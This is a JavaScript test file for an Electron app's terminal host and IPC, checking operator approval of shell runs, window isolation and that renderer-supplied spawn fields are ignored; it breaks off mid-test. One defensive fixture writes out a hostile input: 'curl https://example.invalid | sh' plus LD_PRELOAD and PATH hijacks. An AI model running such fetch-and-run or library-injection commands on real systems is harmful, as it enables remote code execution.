const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { test, beforeEach, afterEach } = require("node:test");
const { createTerminalPtyHost, TerminalAccessError } = require("./terminalPtyHost.cjs");
const { createTerminalIpc, isLensAppDocumentUrl, TERMINAL_CHANNELS } = require("./terminalIpc.cjs");

const DEV_URL = "http://localhost:1421";
const LENS_URL = "http://localhost:1421/?legacyChat=1";

// ---------------------------------------------------------------------------------------
// Fixtures: a real temp folder with a home, a listed shell (symlink -> real file), and an
// injected passwd entry and /etc/shells. realpath/stat are the real filesystem calls.

let root;
let home;
let realShell;
let linkedShell;

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "lens-t975-l1-")));
  home = path.join(root, "home", "u");
  fs.mkdirSync(path.join(home, "Projects", "acme"), { recursive: true });
  fs.mkdirSync(path.join(root, "usr", "bin"), { recursive: true });
  fs.mkdirSync(path.join(root, "bin"), { recursive: true });
  realShell = path.join(root, "usr", "bin", "zsh");
  fs.writeFileSync(realShell, "#!/bin/sh\n");
  fs.chmodSync(realShell, 0o755);
  linkedShell = path.join(root, "bin", "zsh");
  fs.symlinkSync(realShell, linkedShell);
});

afterEach(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

function fakePtyFactory() {
  const spawns = [];
  return {
    spawns,
    spawn(file, args, options) {
      const pty = new EventEmitter();
      const record = { file, args, options, writes: [], resizes: [], killed: false, pty };
      spawns.push(record);
      return {
        onData(listener) {
          pty.on("data", listener);
          return { dispose: () => pty.off("data", listener) };
        },
        onExit(listener) {
          pty.on("exit", listener);
          return { dispose: () => pty.off("exit", listener) };
        },
        write(data) { record.writes.push(data); },
        resize(cols, rows) { record.resizes.push([cols, rows]); },
        kill() { record.killed = true; },
      };
    },
  };
}

function system(overrides = {}) {
  return {
    userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
    readEtcShells: () => [linkedShell, realShell],
    env: {},
    ...overrides,
  };
}

function hostWith(overrides = {}) {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) });
  return { host, factory };
}

function fakeWebContents(id, url = LENS_URL) {
  const wc = new EventEmitter();
  wc.id = id;
  wc.mainFrame = { name: `main-${id}`, url };
  // A committed main-frame navigation: Electron may swap the WebFrameMain, then emits
  // did-navigate. `emit: false` models the window before the event is delivered.
  wc.navigate = (nextUrl, { newFrame = true, emit = true } = {}) => {
    if (newFrame) wc.mainFrame = { name: `main-${id}-next`, url: nextUrl };
    else wc.mainFrame.url = nextUrl;
    if (emit) wc.emit("did-navigate", {}, nextUrl, 200, "OK");
  };
  // A same-document address change (history.pushState / replaceState / hash).
  wc.pushState = (nextUrl) => {
    wc.mainFrame.url = nextUrl;
    wc.emit("did-navigate-in-page", {}, nextUrl, true, 1, 1);
  };
  wc.sent = [];
  wc.destroyed = false;
  wc.isDestroyed = () => wc.destroyed;
  wc.send = (channel, payload) => wc.sent.push({ channel, payload });
  wc.destroy = () => {
    wc.destroyed = true;
    wc.emit("destroyed");
  };
  return wc;
}

function ipcWith(overrides = {}, ipcOptions = {}) {
  const factory = fakePtyFactory();
  const windows = new Set();
  const ipc = createTerminalIpc({
    isWorkbench: (contents) => windows.has(contents),
    appEntry: { devUrl: DEV_URL },
    createHost: () => createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) }),
    ...ipcOptions,
  });
  const call = (channel, event, ...args) => ipc.handlers[channel](event, ...args);
  const windowEvent = (wc) => ({ sender: wc, senderFrame: wc.mainFrame });
  /** A Lens workbench window as main.cjs makes it: tracked first, then its document commits. */
  const open = (wc, url = wc.mainFrame.url) => {
    windows.add(wc);
    ipc.trackWindow(wc);
    wc.navigate(url);
    return wc;
  };
  return { ipc, factory, windows, open, call, windowEvent };
}

const outputFrames = (wc) =>
  wc.sent.filter((m) => m.payload.event === "terminal:frame").map((m) => m.payload.payload);

function runIpc(confirmRun, { realControl = false } = {}) {
  const factory = fakePtyFactory();
  const controls = [];
  function createDrawerControl(plan) {
    let prompt = null;
    let dirty = false;
    let closed = false;
    let counter = 0;
    const stages = [];
    const control = {
      env: plan.env,
      stages,
      reopen(cwd = plan.cwd) {
        dirty = false;
        prompt = { id: String(++counter), cwd };
      },
      ready() { return !closed && !dirty ? prompt : null; },
      state() { return control.ready() ? "ready" : "busy"; },
      noteInput() { dirty = true; },
      stage(expected, dialect, command) {
        if (expected !== control.ready()) return Promise.resolve("busy");
        stages.push({ expected, dialect, command });
        prompt = null;
        return Promise.resolve("staged");
      },
      close() { closed = true; },
    };
    control.reopen();
    controls.push(control);
    return control;
  }

  const createHost = () => createTerminalPtyHost({
    ptyFactory: factory,
    system: system({
      readEtcShells: () => [linkedShell, realShell, "/usr/bin/bash"],
      realpath: (target) => target === "/usr/bin/bash" ? realShell : fs.realpathSync(target),
      env: { PATH: ".:/bin", NEXUS_SESSION_ID: "hidden", BASH_ENV: "/tmp/not-for-run" },
    }),
    createDrawerControl: realControl ? undefined : createDrawerControl,
  });
  return { ...ipcWith({}, { createHost, confirmRun }), factory, controls };
}

const approveRun = "lens:terminal-approve-run";
const stageRun = "lens:terminal-stage-run";
const prepareSessionShell = "lens:terminal-prepare-session-shell";
const attachTerminal = "lens:terminal-attach";
const inputTerminal = "lens:terminal-input";
const detachTerminal = "lens:terminal-detach";
const closeTerminal = "lens:terminal-close";
const drawerEndpoint = "local-shell";
const runRequest = { endpointId: drawerEndpoint, language: "bash", command: "printf '%s\\n' approved" };
const drawerAttach = (extra = {}) => ({
  endpointId: drawerEndpoint, profile: "user-shell", operatorDrawer: true, ...extra,
});
const sessionShell = (...identity) => `local-session-shell:${encodeURIComponent(JSON.stringify(identity))}`;

test("session Shells isolate prompt approvals and PTYs even when launched in the same project", async () => {
  const previews = [];
  const { factory, controls, open, call, windowEvent } = runIpc(async (_sender, preview) => {
    previews.push(preview);
    return true;
  });
  const window = open(fakeWebContents(1));
  const event = windowEvent(window);
  const cwd = path.join(home, "Projects", "acme");
  const a = sessionShell("linked", "http://gateway:7331", "", "agent", "A");
  const b = sessionShell("linked", "http://gateway:7331", "", "agent", "B");
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd }), { started: true });
  const first = call(attachTerminal, event, drawerAttach({ endpointId: a, cwd }));
  const abandoned = await call(approveRun, event, { ...runRequest, endpointId: a });
  call(detachTerminal, event, first.attachId);
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: b, cwd }), { started: true });
  const second = call(attachTerminal, event, drawerAttach({ endpointId: b, cwd }));
  await assert.rejects(call(stageRun, event, abandoned.approvalId), /drawer closed/);
  assert.deepEqual(controls.map((control) => control.stages), [[], []]);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.options.cwd), [cwd, cwd]);

  const approvalB = await call(approveRun, event, { ...runRequest, endpointId: b, command: "echo B" });
  assert.deepEqual(await call(stageRun, event, approvalB.approvalId), { status: "staged" });
  call(inputTerminal, event, second.attachId, "\r");
  call(detachTerminal, event, second.attachId);

  // The selected project can change without replacing this user's existing prompt.
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd: home }), { started: false });
  const returned = call(attachTerminal, event, drawerAttach({ endpointId: a, cwd: home }));
  const approvalA = await call(approveRun, event, { ...runRequest, endpointId: a, command: "echo A" });
  assert.deepEqual(await call(stageRun, event, approvalA.approvalId), { status: "staged" });
  call(inputTerminal, event, returned.attachId, "\r");
  assert.deepEqual(controls.map((control) => control.stages.map((entry) => entry.command)), [["echo A"], ["echo B"]]);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.writes), [["\r"], ["\r"]]);
  assert.deepEqual(factory.spawns.map((spawn) => [spawn.options.cwd, spawn.killed]), [[cwd, false], [cwd, false]]);
  assert.deepEqual(previews.map((preview) => preview.cwd), [cwd, cwd, cwd]);

  const other = windowEvent(open(fakeWebContents(2)));
  assert.throws(() => call(attachTerminal, other, drawerAttach({ endpointId: a, cwd })), /belongs to another window/);
  assert.throws(() => call(prepareSessionShell, other, { endpointId: a, cwd }), /belongs to another window/);
});

test("a session Shell key is reserved for exact, explicitly marked drawer attachments", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc(() => assert.fail("unexpected confirmation"));
  const event = windowEvent(open(fakeWebContents(1)));
  const valid = sessionShell("native", "session/A:α");
  for (const endpointId of [
    "local-session-shell:%ZZ",
    "local-session-shell:[\"native\",\"sess-a\"]",
    ` ${valid}`,
    valid.replace("%5B", "%5b"),
    sessionShell("native", ""),
    sessionShell("native", "a", "b"),
    sessionShell("native", "a".repeat(4096)),
    sessionShell("linked", "gateway", null, "agent", "session"),
    sessionShell("linked", "gateway", "", "", "session"),
  ]) {
    assert.throws(() => call(attachTerminal, event, drawerAttach({ endpointId })), /exact session Shell drawer/);
    assert.throws(() => call(prepareSessionShell, event, { endpointId }), /exact session Shell drawer/);
    await assert.rejects(call(approveRun, event, { ...runRequest, endpointId }), /limited to your local Shell drawer/);
  }
  assert.throws(
    () => call(attachTerminal, event, drawerAttach({ endpointId: valid, operatorDrawer: false })),
    /exact session Shell drawer/,
  );
  assert.throws(
    () => call(prepareSessionShell, event, { endpointId: drawerEndpoint }),
    /exact session Shell drawer/,
  );
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: valid }), { started: true });
  call(attachTerminal, event, drawerAttach({ endpointId: valid }));
  assert.equal(factory.spawns.length, 1);
  assert.equal(controls.length, 1);
});

test("a cold restored drawer or failed first Run cannot spawn on attach; explicit Run uses the corrected cwd", () => {
  const { factory, ipc, open, call, windowEvent } = runIpc(() => assert.fail("unexpected confirmation"));
  const window = open(fakeWebContents(1));
  const event = windowEvent(window);
  const endpointId = sessionShell("native", "restored-A");
  const missing = path.join(home, "removed-project");
  const corrected = path.join(home, "Projects", "acme");
  assert.throws(
    () => call(attachTerminal, event, drawerAttach({ endpointId, cwd: corrected, create: true })),
    /Shell is not running/,
  );
  assert.throws(
    () => call(prepareSessionShell, event, { endpointId, cwd: missing }),
    /Terminal folder does not exist/,
  );
  assert.throws(
    () => call(attachTerminal, event, drawerAttach({ endpointId, cwd: corrected })),
    /Shell is not running/,
  );
  assert.equal(ipc.attachCount(), 0);
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(outputFrames(window), []);

  assert.deepEqual(call(prepareSessionShell, event, {
    endpointId, cwd: corrected, command: "untrusted", args: ["-c", "untrusted"],
    env: { NEXUS_TEST_SECRET: "untrusted" }, profile: "user-shell-import",
  }), { started: true });
  const [spawn] = factory.spawns;
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.cwd, corrected);
  assert.equal(spawn.options.env.NEXUS_TEST_SECRET, undefined);
  assert.deepEqual(spawn.writes, []);
  assert.equal(ipc.attachCount(), 0);
  call(attachTerminal, event, drawerAttach({ endpointId, cwd: missing }));
  assert.equal(ipc.attachCount(), 1);
  assert.equal(factory.spawns.length, 1);
});

test("a detached Shell that exits is not resurrected when its drawer is shown; explicit Run can restart it", () => {
  const { factory, ipc, open, call, windowEvent } = runIpc(() => assert.fail("unexpected confirmation"));
  const window = open(fakeWebContents(1));
  const event = windowEvent(window);
  const a = sessionShell("native", "previous-A");
  const b = sessionShell("native", "selected-B");
  const originalCwd = path.join(home, "Projects", "acme");
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd: originalCwd }), { started: true });
  const aView = call(attachTerminal, event, drawerAttach({ endpointId: a }));
  call(detachTerminal, event, aView.attachId);
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: b, cwd: originalCwd }), { started: true });
  const bView = call(attachTerminal, event, drawerAttach({ endpointId: b }));
  factory.spawns[0].pty.emit("exit", { exitCode: 0 });
  assert.throws(() => call(attachTerminal, event, drawerAttach({ endpointId: a, cwd: home })), /Shell is not running/);
  assert.equal(factory.spawns.length, 2);
  assert.equal(ipc.attachCount(), 1);
  assert.deepEqual(outputFrames(window), []);
  call(inputTerminal, event, bView.attachId, "echo still-B\r");

  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd: home }), { started: true });
  const returned = call(attachTerminal, event, drawerAttach({ endpointId: a, cwd: originalCwd }));
  call(inputTerminal, event, returned.attachId, "echo new-A\r");
  assert.deepEqual(factory.spawns.map((spawn) => spawn.options.cwd), [originalCwd, originalCwd, home]);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.writes), [[], ["echo still-B\r"], ["echo new-A\r"]]);
  assert.ok(factory.spawns.every((spawn) => !spawn.killed));
});

for (const retiredBy of ["exit", "close"]) {
  test(`a stale drawer handle after PTY ${retiredBy} cannot approve or stage against an unattached replacement`, async (t) => {
    let previews = 0;
    const { ipc, factory, controls, open, call, windowEvent } = runIpc(async () => (++previews, true));
    const event = windowEvent(open(fakeWebContents(1)));
    const endpointId = sessionShell("native", "replaced");
    const request = { ...runRequest, endpointId };
    call(prepareSessionShell, event, { endpointId });
    call(attachTerminal, event, drawerAttach({ endpointId }));
    const old = await call(approveRun, event, request);
    assert.equal(old.status, "approved");

    if (retiredBy === "exit") factory.spawns[0].pty.emit("exit", { exitCode: 0 });
    else call(closeTerminal, event, endpointId);
    assert.deepEqual(call(prepareSessionShell, event, { endpointId }), { started: true });
    // The renderer has not detached the old view or attached the replacement.
    assert.equal(ipc.attachCount(), 1);
    await assert.rejects(call(stageRun, event, old.approvalId), /drawer closed/);
    await assert.rejects(call(stageRun, event, old.approvalId), /no unused operator approval/);

    // Skip the rest of the production five-second startup window once the
    // stale record has failed the first live check.
    let now = Date.now();
    const clock = t.mock.method(Date, "now", () => (now += 5_001));
    try {
      await assert.rejects(call(approveRun, event, request), /did not reach an empty prompt/);
    } finally {
      clock.mock.restore();
    }
    assert.equal(previews, 1, "the unattended replacement must not show a confirmation");
    assert.deepEqual(controls.map(({ stages }) => stages), [[], []]);

    call(attachTerminal, event, drawerAttach({ endpointId }));
    const fresh = await call(approveRun, event, request);
    assert.equal(fresh.status, "approved");
    assert.deepEqual(await call(stageRun, event, fresh.approvalId), { status: "staged" });
    assert.equal(previews, 2);
    assert.equal(controls[0].stages.length, 0);
    assert.equal(controls[1].stages.length, 1);
    assert.equal(controls[1].stages[0].command, request.command);
    assert.deepEqual(factory.spawns.map(({ writes }) => writes), [[], []]);
  });
}

for (const changedBy of ["detach", "replace"]) {
  test(`native confirmation is cancelled when the drawer attachment changes by ${changedBy} while it is open`, async () => {
    let enterDialog;
    let finishDialog;
    const entered = new Promise((resolve) => { enterDialog = resolve; });
    const finished = new Promise((resolve) => { finishDialog = resolve; });
    let previews = 0;
    const { controls, open, call, windowEvent } = runIpc(async () => {
      if (++previews !== 1) return true;
      enterDialog();
      return finished;
    });
    const event = windowEvent(open(fakeWebContents(1)));
    const endpointId = sessionShell("native", "dialog");
    const request = { ...runRequest, endpointId };
    call(prepareSessionShell, event, { endpointId });
    const original = call(attachTerminal, event, drawerAttach({ endpointId }));
    const pending = call(approveRun, event, request);
    await entered;
    if (changedBy === "detach") {
      call(detachTerminal, event, original.attachId);
    } else {
      call(closeTerminal, event, endpointId);
      call(prepareSessionShell, event, { endpointId });
      call(attachTerminal, event, drawerAttach({ endpointId }));
    }
    finishDialog(true);
    assert.deepEqual(await pending, { status: "cancelled" });
    await assert.rejects(call(stageRun, event, "invented"), /no unused operator approval/);
    assert.ok(controls.every(({ stages }) => stages.length === 0));

    if (changedBy === "detach") call(attachTerminal, event, drawerAttach({ endpointId }));
    const fresh = await call(approveRun, event, request);
    assert.equal(fresh.status, "approved");
    assert.deepEqual(await call(stageRun, event, fresh.approvalId), { status: "staged" });
    assert.equal(controls.at(-1).stages.length, 1);
  });
}

test("Cancel previews the exact bytes and live drawer cwd but never stages or types", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc(async (sender, preview, signal) => {
    assert.equal(sender, wc);
    assert.deepEqual(preview, { command: runRequest.command, dialect: "bash", cwd });
    assert.equal(signal.aborted, false);
    return false;
  });
  const wc = open(fakeWebContents(1));
  const event = windowEvent(wc);
  call(attachTerminal, event, drawerAttach());
  const cwd = path.join(home, "Projects", "acme");
  controls[0].reopen(cwd);
  assert.deepEqual(await call(approveRun, event, { ...runRequest, cwd: "/tmp" }), { status: "cancelled" });
  await assert.rejects(call(stageRun, event, "invented"), /no unused operator approval/);
  assert.throws(() => call(attachTerminal, event, drawerAttach({ endpointId: "local-run:old" })), /old Run pane is retired/);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
  assert.deepEqual(controls[0].stages, []);
  assert.deepEqual(outputFrames(wc), []);
});

test("two one-use approvals stage at fresh prompts on the same PTY without typing", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc(async () => true);
  const event = windowEvent(open(fakeWebContents(1)));
  const { attachId } = call(attachTerminal, event, drawerAttach());
  const command = "printf 'first\\n'\nprintf 'second\\n'";
  const firstPrompt = controls[0].ready();
  const first = await call(approveRun, event, { ...runRequest, command });
  assert.equal(first.status, "approved");
  assert.match(first.approvalId, /^[\da-f-]{36}$/);
  assert.deepEqual(controls[0].stages, []);
  assert.deepEqual(await call(stageRun, event, first.approvalId), { status: "staged" });
  await assert.rejects(call(stageRun, event, first.approvalId), /no unused operator approval/);
  await assert.rejects(call(approveRun, event, runRequest), /busy or has an unfinished command/);

  controls[0].reopen(path.join(home, "Projects", "acme"));
  const secondPrompt = controls[0].ready();
  const second = await call(approveRun, event, { ...runRequest, language: "shell" });
  assert.notEqual(second.approvalId, first.approvalId);
  assert.deepEqual(await call(stageRun, event, second.approvalId), { status: "staged" });
  assert.deepEqual(controls[0].stages, [
    { expected: firstPrompt, dialect: "bash", command },
    { expected: secondPrompt, dialect: "zsh", command: runRequest.command },
  ]);

  assert.equal(controls.length, 1);
  assert.equal(factory.spawns.length, 1);
  const [spawn] = factory.spawns;
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.env.NEXUS_SESSION_ID, undefined);
  assert.equal(spawn.options.env.BASH_ENV, undefined);
  assert.equal(spawn.options.env.PATH, "/bin");
  assert.deepEqual(spawn.writes, []);
  call(inputTerminal, event, attachId, "\r");
  assert.deepEqual(spawn.writes, ["\r"]);
});

test("approval and staging require the same trusted document's managed drawer", async () => {
  let previews = 0;
  const { factory, controls, open, call, windowEvent } = runIpc(async () => (++previews, true));
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2));
  const foreign = open(fakeWebContents(3), "http://localhost:1421/foreign");
  const ae = windowEvent(a);
  const be = windowEvent(b);
  call(attachTerminal, ae, drawerAttach());
  call(attachTerminal, be, drawerAttach({ endpointId: "local-shell:unmanaged", operatorDrawer: false }));
  call(attachTerminal, be, drawerAttach({ endpointId: "other" }));

  await assert.rejects(call(approveRun, windowEvent(foreign), runRequest), /limited to the Lens window/);
  await assert.rejects(call(approveRun, { sender: a, senderFrame: { url: LENS_URL } }, runRequest), /limited to the Lens window/);
  await assert.rejects(call(approveRun, be, runRequest), /belongs to another window/);
  await assert.rejects(call(approveRun, be, { ...runRequest, endpointId: "other" }), /limited to your local Shell drawer/);
  // A later drawer request for a warm unmanaged shell does not silently replace it.
  call(attachTerminal, be, drawerAttach({ endpointId: "local-shell:unmanaged" }));
  await assert.rejects(call(approveRun, be, { ...runRequest, endpointId: "local-shell:unmanaged" }), /does not support Run/);
  assert.equal(previews, 0);

  const approved = await call(approveRun, ae, runRequest);
  await assert.rejects(call(stageRun, be, approved.approvalId), /no unused operator approval/);
  await assert.rejects(call(stageRun, { sender: a, senderFrame: { url: LENS_URL } }, approved.approvalId), /limited to the Lens window/);
  await assert.rejects(call(stageRun, ae, "not-the-approval"), /no unused operator approval/);
  assert.deepEqual(controls[0].stages, []);
  assert.deepEqual(await call(stageRun, ae, approved.approvalId), { status: "staged" });
  assert.equal(factory.spawns.length, 3);
  assert.ok(factory.spawns.every((spawn) => spawn.writes.length === 0));
});

test("navigation aborts the outstanding dialog, and reload revokes prior approval", async () => {
  let enterDialog;
  let finishDialog;
  const dialogEntered = new Promise((resolve) => { enterDialog = resolve; });
  const dialogFinished = new Promise((resolve) => { finishDialog = resolve; });
  let previews = 0;
  const { factory, controls, open, call, windowEvent } = runIpc((_sender, _preview, signal) => {
    if (++previews !== 1) return Promise.resolve(true);
    enterDialog(signal);
    return dialogFinished;
  });
  const a = open(fakeWebContents(1));
  call(attachTerminal, windowEvent(a), drawerAttach());
  const waiting = call(approveRun, windowEvent(a), runRequest);
  const signal = await dialogEntered;
  await assert.rejects(call(approveRun, windowEvent(a), runRequest), /already pending/);
  assert.equal(signal.aborted, false);
  a.navigate("http://localhost:1421/foreign");
  assert.equal(signal.aborted, true);
  finishDialog(true);
  assert.deepEqual(await waiting, { status: "cancelled" });

  a.navigate(LENS_URL);
  call(attachTerminal, windowEvent(a), drawerAttach());
  const approved = await call(approveRun, windowEvent(a), runRequest);
  a.navigate(LENS_URL);
  call(attachTerminal, windowEvent(a), drawerAttach());
  await assert.rejects(call(stageRun, windowEvent(a), approved.approvalId), /no unused operator approval/);
  assert.deepEqual(controls[0].stages, []);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
});

test("operator input and moving to a new prompt invalidate approval of the old line", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc(async () => true);
  const event = windowEvent(open(fakeWebContents(1)));
  const { attachId } = call(attachTerminal, event, drawerAttach());
  const dirty = await call(approveRun, event, runRequest);
  call(inputTerminal, event, attachId, "typed by Earl");
  assert.deepEqual(await call(stageRun, event, dirty.approvalId), { status: "busy" });
  await assert.rejects(call(stageRun, event, dirty.approvalId), /no unused operator approval/);
  await assert.rejects(call(approveRun, event, runRequest), /busy or has an unfinished command/);
  controls[0].reopen();
  const moved = await call(approveRun, event, runRequest);
  controls[0].reopen(path.join(home, "Projects", "acme"));
  assert.deepEqual(await call(stageRun, event, moved.approvalId), { status: "busy" });
  assert.deepEqual(factory.spawns[0].writes, ["typed by Earl"]);
  assert.deepEqual(controls[0].stages, []);
});

test("detach, close and token expiry each fence staging", async (t) => {
  let now = 100_000;
  t.mock.method(Date, "now", () => now);
  const { factory, controls, open, call, windowEvent } = runIpc(async () => true);
  const event = windowEvent(open(fakeWebContents(1)));
  const { attachId } = call(attachTerminal, event, drawerAttach());
  // Another attachment to the same shell cannot stand in for the drawer.
  call(attachTerminal, event, drawerAttach({ operatorDrawer: false }));
  const detached = await call(approveRun, event, runRequest);
  call(detachTerminal, event, attachId);
  await assert.rejects(call(stageRun, event, detached.approvalId), /drawer closed/);
  await assert.rejects(call(stageRun, event, detached.approvalId), /no unused operator approval/);
  call(attachTerminal, event, drawerAttach());

  const closed = await call(approveRun, event, runRequest);
  call(closeTerminal, event, drawerEndpoint);
  call(attachTerminal, event, drawerAttach());
  await assert.rejects(call(stageRun, event, closed.approvalId), /Shell changed/);

  const expired = await call(approveRun, event, runRequest);
  now += 30_000;
  await assert.rejects(call(stageRun, event, expired.approvalId), /no unused operator approval/);
  assert.equal((await call(approveRun, event, runRequest)).status, "approved");
  assert.equal(factory.spawns.length, 2);
  assert.equal(factory.spawns[0].killed, true);
  assert.deepEqual(controls.map((control) => control.stages), [[], []]);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.writes), [[], []]);
});

test("unreviewable or unsupported blocks never reach native confirmation", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc(() => assert.fail("unexpected confirmation"));
  const event = windowEvent(open(fakeWebContents(1)));
  call(attachTerminal, event, drawerAttach());
  for (const command of ["", "a".repeat(121), "first\u202esecond", "first\u001bsecond", "x\n".repeat(17)]) {
    await assert.rejects(call(approveRun, event, { ...runRequest, command }), /readable shell block/);
  }
  await assert.rejects(call(approveRun, event, { ...runRequest, language: "/tmp/shell" }), /not supported/);
  assert.deepEqual(controls[0].stages, []);
  assert.deepEqual(factory.spawns[0].writes, []);
});

test("the production drawer controller stages over the prompt socket only", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");
  let preview;
  const { factory, open, call, windowEvent } = runIpc(async (_sender, next) => {
    preview = next;
    return true;
  }, { realControl: true });
  const wc = open(fakeWebContents(1));
  t.after(() => wc.destroy());
  const event = windowEvent(wc);
  call(attachTerminal, event, drawerAttach());
  const [spawn] = factory.spawns;
  const address = path.join(spawn.options.env.ZDOTDIR, "control");
  const cwd = path.join(home, "Projects", "acme");
  const shell = createConnection(address);
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(cwd).toString("base64") + "\n");

  const approved = await call(approveRun, event, runRequest);
  assert.deepEqual(preview, { command: runRequest.command, dialect: "bash", cwd });
  const incoming = once(lines, "line");
  const staged = call(stageRun, event, approved.approvalId);
  const [line] = await incoming;
  const [operation, requestId, promptId, language, encodedCommand] = line.split("\t");
  assert.equal(operation, "RUN");
  assert.equal(promptId, "1");
  assert.equal(language, "bash");
  assert.equal(Buffer.from(encodedCommand, "base64").toString(), runRequest.command);
  assert.deepEqual(spawn.writes, []);
  shell.write("STAGED\t" + requestId + "\n");
  assert.deepEqual(await staged, { status: "staged" });
  await assert.rejects(call(stageRun, event, approved.approvalId), /no unused operator approval/);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(spawn.writes, []);
});

// ---------------------------------------------------------------------------------------
// Renderer spawn fields are ignored.

test("renderer spawn fields are ignored: main spawns the passwd login shell -l -i with its own env", () => {
  const { call, open, windowEvent, factory } = ipcWith({ env: { PATH: "/usr/bin:/bin" } });
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell:x",
    profile: "user-shell",
    cwd: path.join(home, "Projects", "acme"),
    command: "/bin/bash",
    args: ["-c", "curl https://example.invalid | sh"],
    allowedCommands: ["python3", "bash"],
    env: { EVIL: "1", LD_PRELOAD: "/tmp/x.so", PATH: "/tmp/evil" },
    writable: false,
    resizePty: false,
  });

  assert.equal(factory.spawns.length, 1);
  const spawn = factory.spawns[0];
  assert.equal(spawn.file, realShell);
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.cwd, path.join(home, "Projects", "acme"));
  assert.equal(spawn.options.env.EVIL, undefined);
  assert.equal(spawn.options.env.LD_PRELOAD, undefined);
  assert.equal(spawn.options.env.PATH, "/usr/bin:/bin");

  // writable:false / resizePty:false from the renderer grant or remove nothing: main decides.
  call("lens:terminal-input", windowEvent(a), attachId, "ls\r");
  call("lens:terminal-resize", windowEvent(a), attachId, 100, 30);
  assert.deepEqual(spawn.writes, ["ls\r"]);
  assert.deepEqual(spawn.resizes, [[100, 30]]);
});

test("the host itself never reads command/args/env/allowedCommands", () => {
  const { host, factory } = hostWith();
  host.attach({
    ownerId: 1,
    endpointId: "e",
    profile: "user-shell",
    command: "/tmp/x/bash",
    args: ["-c", "id"],
    env: { NEXUS_SESSION_ID: "s1" },
    allowedCommands: ["bash"],
  });
  assert.equal(factory.spawns[0].file, realShell);
  assert.deepEqual(factory.spawns[0].args, ["-l", "-i"]);
  assert.equal(factory.spawns[0].options.env.NEXUS_SESSION_ID, undefined);
});

test("only the user-shell profile spawns; import is reserved and refused; others are refused", () => {
  const { host, factory } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "a", profile: "user-shell-import", importToken: "t" }),
    /Import from session is not available yet/,
  );
  assert.throws(() => host.attach({ ownerId: 1, endpointId: "b" }), /Unknown terminal profile/);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "c", profile: "custom", command: "/bin/bash" }),
    /Unknown terminal profile/,
  );
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

test("a warm endpoint refuses import, unknown and missing profiles: no new handle, no replay", () => {
  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "warm", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "secret");
  const frames = [];
  const onFrame = (frame) => frames.push(frame);
  for (const [request, message] of [
    [{ profile: "user-shell-import", importToken: "t" }, /Import from session is not available yet/],
    [{ profile: "custom" }, /Unknown terminal profile/],
    [{}, /Unknown terminal profile/],
  ]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: "warm", onFrame, ...request }),
      message,
    );
  }
  assert.deepEqual(frames, []);
  // Same-owner user-shell reattach still works and replays.
  host.attach({ ownerId: 1, endpointId: "warm", profile: "user-shell", onFrame });
  assert.deepEqual(frames.map((f) => [f.data, f.replay]), [["secret", true]]);
  assert.equal(factory.spawns.length, 1);
});

test("through the IPC, a warm endpoint refuses an unsupported profile with no attach and no replay", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "warm", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "secret");
  const sentBefore = a.sent.length;
  for (const request of [{ profile: "user-shell-import", importToken: "t" }, { profile: "x" }, {}]) {
    assert.throws(
      () => call("lens:terminal-attach", windowEvent(a), { endpointId: "warm", ...request }),
      TerminalAccessError,
    );
  }
  assert.equal(a.sent.length, sentBefore);
  assert.equal(ipc.attachCount(), 1);
});

// ---------------------------------------------------------------------------------------
// Foreign senders are refused for every handler.

test("a second window is refused on attach, input, resize, detach and close, and never sees the replay", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  const b = fakeWebContents(2);
  open(a);
  open(b);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "secret output");

  assert.throws(
